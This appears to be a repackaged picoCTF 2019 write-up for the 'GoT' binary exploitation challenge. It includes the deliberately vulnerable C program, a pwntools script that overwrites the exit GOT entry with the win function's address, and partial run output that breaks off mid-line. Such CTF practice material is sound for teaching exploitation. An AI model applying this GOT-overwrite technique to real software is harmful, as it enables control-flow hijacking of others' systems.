# GoT

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2966CB325EFE75A7`
> Repository: Dvd848/CTFs
> Original path: 2019_picoCTF/GoT.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/GoT.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** picoCTF
**Difficulty:** 

## Description

You can only change one address, here is the problem: program.

## Concept

You can only change one address, here is the problem: program.

## Objective

Reproduce the documented solution for GoT and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Solution:

## Tools

python, pwntools, file

## Phases

### analysis: Description:

You can only change one address, here is the problem: program.

```c
#include 
#include 
#include 

#define FLAG_BUFFER 128

void win() {
  char buf[FLAG_BUFFER];
  FILE *f = fopen("flag.txt","r");
  fgets(buf,FLAG_BUFFER,f);
  puts(buf);
  fflush(stdout);
}

int *pointer;

int main(int argc, char *argv[])
{
  
   puts("You can just overwrite an address, what can you do?\n");
   puts("Input address\n");
   scanf("%d",&pointer);
   puts("Input value?\n");
   scanf("%d",pointer);
   puts("The following line should print the flag\n");
   exit(0);
}
```

### exploitation: Solution:

This challenge is similar to last year's got-shell. We overwrite the .got.plt entry for exit with the address of win, and win gets called instead of exit, printing the flag. Output:

```python
# First, generate a pwntools template using:
# pwn template --host 2019shell1.picoctf.com --user dvdalt --path /problems/got_6_6847d8dfcf9a22a7981ba5d338501c50/vuln

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:    Partial RELRO
# Stack:    Canary found
# NX:       NX enabled
# PIE:      No PIE (0x8048000)

import os

if shell is not None:
    shell.set_working_directory(os.path.dirname(remote_path))

io = start()

log.info("Address of 'exit' .got.plt entry: {}".format(hex(exe.got['exit'])))
log.info("Address of 'win': {}".format(hex(exe.symbols['win'])))
io.sendlineafter("Input address", str(exe.got['exit']))
io.sendlineafter("Input value?", str(exe.symbols['win']))
print io.recvall()
```

**Expected:** root@kali:/media/sf_CTFs/pico/GoT# python exploit.py
[*] '/media/sf_CTFs/pico/GoT/vuln'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[+] Connecting to 2019shell1.picoctf.com on port 22: Done
[*] dvdalt@2019shell1.picoctf.com:
    Distro    Ubuntu 18.04
    OS:       linux
    Arch:     amd64
    Version:  4.15.0
    ASLR:     Enabled
[+] Opening new channel: 'pwd': Done
[+] Receiving all data: Done (13B)
[*] Closed SSH channel with 2019shell1.picoctf.com
[*] Working directory: '/tmp/tmp.VgJr6w5yT6'
[+] Opening new channel: 'ln -s /home/dvdalt/* .': Done
[+] Receiving all data: Done (0B)
[*] Closed SSH channel with 2019shell1.picoctf.com
[*] Working directory: '/problems/got_6_6847d8dfcf9a22a7981ba5d338501c50'
[+] Starting remote process '/problems/got_6_6847d8dfcf9a22a7981ba5d338501c50/vuln' on 2019shell1.picoctf.com: pid 126609
[*] Address of 'exit' .got.plt entry: 0x804a01c
[*] Address of

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_picoCTF/GoT.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/GoT.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
